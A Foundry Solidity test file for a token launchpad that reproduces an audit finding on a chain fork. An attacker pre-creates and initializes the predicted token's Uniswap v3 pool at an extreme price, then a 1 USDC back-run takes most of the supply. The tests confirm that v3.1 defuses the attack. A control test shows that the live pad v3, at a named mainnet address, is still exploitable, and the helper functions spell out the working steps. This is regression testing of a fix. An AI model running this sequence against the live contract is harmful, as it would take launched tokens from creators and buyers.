// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "forge-std/console2.sol";

import {Launchpad} from "../src/Launchpad.sol";
import {LaunchRouter} from "../src/LaunchRouter.sol";
import {VaultFactory} from "../src/VaultFactory.sol";
import {CommunityPool} from "../src/CommunityPool.sol";
import {MockERC20} from "../src/mocks/MockERC20.sol";
import {IUniswapV3Factory, IUniswapV3Pool} from "../src/interfaces/IUniswapV3.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {IERC20Metadata} from "@openzeppelin/contracts/token/ERC20/extensions/IERC20Metadata.sol";

/// The LIVE pad v3 on Arc (0xc6f9…56C1, Sourcify exact match 2026-09-16). Same LaunchParams and
/// launchAt ABI as v3.1, so the v3.1 struct encodes for it.
interface ILivePadV3 {
    function launchAt(
        Launchpad.LaunchParams calldata p,
        uint256 openMcapUnits,
        uint32 allowlistWindow,
        uint256 baseIn,
        uint256 minTokensOut,
        uint256 deadline
    ) external returns (address token, uint256 tokensOut);
    function poolOf(address token) external view returns (address);
    function router() external view returns (address);
}

/**
 * AUDIT A-1 ON A REAL ARC FORK (2026-10-15): pad v3.1 vs the live pad v3.
 *
 * The attack: the next launch token's address is the pad's next CREATE address, so anyone can
 * `createPool(token, USDC, 3000)` on Arc's real Uniswap v3 factory and `initialize` it at any
 * price before the token exists. The live pad's PoolSnapper.openPool ADOPTS that price and
 * seeds the whole 1e27 supply against it; a 1 USDC back-run then takes most of the supply.
 * v3.1 snaps the pool onto the intended opening price (or abandons it for a fresh tier) first.
 *
 * Arc USDC cannot execute under revm (its transfers go through 0xef precompiles, see
 * ArcMainnetFork.t.sol), so a standard 6-dp ERC-20 is etched at 0x3600 for both pads. Everything
 * else - the factory, pool code, the live pad and its router - is the real Arc state.
 *
 * Chain-guarded on 5042, so a normal `forge test` skips it:
 *   anvil --fork-url https://rpc.mainnet.arc.io --port 8556 --silent &
 *   forge test --match-contract PadV31PreInitFork --rpc-url http://127.0.0.1:8556 \
 *     --skip 'lib/v3-core/**' --skip 'src/vendor/**' -vv
 */
contract PadV31PreInitForkTest is Test {
    uint256 constant DL = type(uint256).max;
    address constant ARC_V3_FACTORY = 0xf0db7b58379503491d857dB50AC9ece64c653918;
    address constant ARC_USDC = 0x3600000000000000000000000000000000000000;
    address constant LIVE_PAD = 0xc6f9a1B6836787710CB86d949e9e67b2558E56C1;
    address constant DEPLOYER = 0xa6274c9b22C127143B201294EDdc51C344444444;
    uint160 constant MIN_SQRT = 4295128739 + 1;
    uint160 constant MAX_SQRT = 1461446703485210103287273052203988822378723970342 - 1;

    Launchpad pad;
    LaunchRouter router;
    address creator = address(0xC0FFEE);
    address attacker = address(0xBAD);
    bool onArc;

    function setUp() public {
        onArc = block.chainid == 5042;
        if (!onArc) return;
        MockERC20 impl = new MockERC20("USD Coin", "USDC", 6, 0);
        vm.etch(ARC_USDC, address(impl).code); // before the pad: its constructor approves the snapper
        // The v3.1 stack exactly as DeployMainnet.s.sol builds it with padv3-arc-mainnet.env.
        vm.startPrank(DEPLOYER);
        pad = new Launchpad(ARC_V3_FACTORY, ARC_USDC, DEPLOYER, 10, 0, 5000, address(new VaultFactory()), 1_000e6);
        router = new LaunchRouter(ARC_V3_FACTORY, ARC_USDC, pad.FEE_TIER(), address(pad));
        pad.setRouter(address(router));
        pad.locker().setCommunityImpl(address(new CommunityPool()));
        vm.stopPrank();
    }

    function _params(string memory n, string memory s) internal pure returns (Launchpad.LaunchParams memory) {
        return Launchpad.LaunchParams(
            n, s, "ipfs://x", Launchpad.Mode.V3LP, Launchpad.Category.MEME, 0, Launchpad.LpMode.LOCK,
            0, 0, address(0), 0, 0, 0, address(0)
        );
    }

    function _target(address token, uint256 mcap) internal view returns (uint160) {
        uint256 q = mcap * pad.mcapUnitOf(ARC_USDC);
        uint256 t = pad.TOTAL_SUPPLY();
        bool t0 = token < ARC_USDC;
        return pad.snapper().encodeSqrtPrice(t0 ? q : t, t0 ? t : q);
    }

    /// Attacker front-runs the launch: creates the predicted token's 0.3% pool and parks its price.
    function _preInit(address padAddr, uint160 sqrtP) internal returns (address token, address pool) {
        token = vm.computeCreateAddress(padAddr, vm.getNonce(padAddr));
        vm.startPrank(attacker);
        pool = IUniswapV3Factory(ARC_V3_FACTORY).createPool(token, ARC_USDC, 3000);
        IUniswapV3Pool(pool).initialize(sqrtP);
        vm.stopPrank();
    }

    function _dustBuy(address routerAddr, address token) internal returns (uint256 got) {
        MockERC20(ARC_USDC).mint(attacker, 1e6); // 1 USDC
        vm.startPrank(attacker);
        IERC20(ARC_USDC).approve(routerAddr, type(uint256).max);
        try LaunchRouter(routerAddr).buy(token, 1e6, 1, attacker, DL) returns (uint256 out) { got = out; } catch {}
        vm.stopPrank();
    }

    /// v3.1: whatever price the attacker parks the pre-created pool at, the launch opens at
    /// target and a 1 USDC back-run gets a speck (at the default $5,000 cap: ~0.02%).
    function _assertDefused(uint160 parkedCheap, string memory label) internal {
        (address predicted,) = _preInit(address(pad), parkedCheap);
        vm.prank(creator);
        (address token,) = pad.launchAt(_params("Herd", "HERD"), 0, 0, 0, 0, DL);
        assertEq(token, predicted, "prediction held");
        (uint160 price,,,,,,) = IUniswapV3Pool(pad.poolOf(token)).slot0();
        assertEq(price, _target(token, pad.DEFAULT_OPEN_MCAP()), "opens at the intended price");
        uint256 got = _dustBuy(address(router), token);
        console2.log(label, "v3.1: 1 USDC back-run took bps of supply:", got * 10000 / pad.TOTAL_SUPPLY());
        assertGt(got, 0, "the market works");
        assertLt(got, pad.TOTAL_SUPPLY() / 100, "1 USDC cannot take even 1% of the supply");
    }

    function test_v31_preinit_at_floor_is_defused() public {
        if (!onArc) return;
        address next = vm.computeCreateAddress(address(pad), vm.getNonce(address(pad)));
        _assertDefused(next < ARC_USDC ? MIN_SQRT : MAX_SQRT, "floor");
    }

    function test_v31_preinit_1000x_cheap_is_defused() public {
        if (!onArc) return;
        address next = vm.computeCreateAddress(address(pad), vm.getNonce(address(pad)));
        uint160 t = _target(next, pad.DEFAULT_OPEN_MCAP());
        // price is sqrt^2: /32 on sqrt is ~1,000x cheaper token whichever side it sits on
        _assertDefused(next < ARC_USDC ? t / 32 : t * 32, "1000x-cheap");
    }

    function test_v31_preinit_1000x_expensive_is_defused() public {
        if (!onArc) return;
        address next = vm.computeCreateAddress(address(pad), vm.getNonce(address(pad)));
        uint160 t = _target(next, pad.DEFAULT_OPEN_MCAP());
        _assertDefused(next < ARC_USDC ? t * 32 : t / 32, "1000x-expensive");
    }

    /// The creator's own opening buy through launchAt (the Herd flow) is unaffected by a
    /// pre-created pool: same tokens as on an untouched launch at the same cap.
    function test_v31_creator_opening_buy_matches_clean_launch() public {
        if (!onArc) return;
        uint256 spend = 50e6;
        uint256 snap = vm.snapshotState();
        MockERC20(ARC_USDC).mint(creator, spend);
        vm.startPrank(creator);
        IERC20(ARC_USDC).approve(address(pad), spend);
        (, uint256 clean) = pad.launchAt(_params("Herd", "HERD"), 10_000, 0, spend, 1, DL);
        vm.stopPrank();
        vm.revertToState(snap);

        address next = vm.computeCreateAddress(address(pad), vm.getNonce(address(pad)));
        _preInit(address(pad), next < ARC_USDC ? MIN_SQRT : MAX_SQRT);
        MockERC20(ARC_USDC).mint(creator, spend);
        vm.startPrank(creator);
        IERC20(ARC_USDC).approve(address(pad), spend);
        (address token, uint256 attacked) = pad.launchAt(_params("Herd", "HERD"), 10_000, 0, spend, 1, DL);
        vm.stopPrank();
        console2.log("creator 50 USDC at $10k cap: clean / pre-inited tokens", clean, attacked);
        assertEq(attacked, clean, "a pre-created pool changes nothing for the creator");
        assertEq(IERC20(token).balanceOf(creator), attacked, "creator holds the opening buy");
        assertEq(IERC20(ARC_USDC).balanceOf(creator), 0, "spent exactly the opening buy");
    }

    /// CONTROL: the same attack against the LIVE pad v3 on this fork succeeds. This is why
    /// Herd must not launch through it.
    function test_live_pad_v3_is_still_exploitable() public {
        if (!onArc) return;
        address next = vm.computeCreateAddress(LIVE_PAD, vm.getNonce(LIVE_PAD));
        _preInit(LIVE_PAD, next < ARC_USDC ? MIN_SQRT : MAX_SQRT);
        vm.prank(creator);
        (address token,) = ILivePadV3(LIVE_PAD).launchAt(_params("Herd", "HERD"), 0, 0, 0, 0, DL);
        assertEq(token, next, "prediction held on the live pad");
        uint256 got = _dustBuy(ILivePadV3(LIVE_PAD).router(), token);
        console2.log("LIVE pad v3: 1 USDC back-run took bps of supply:", got * 10000 / 1e27);
        assertGt(got, 1e27 / 2, "live pad: 1 USDC takes over half the supply (A-1 unfixed)");
    }
}
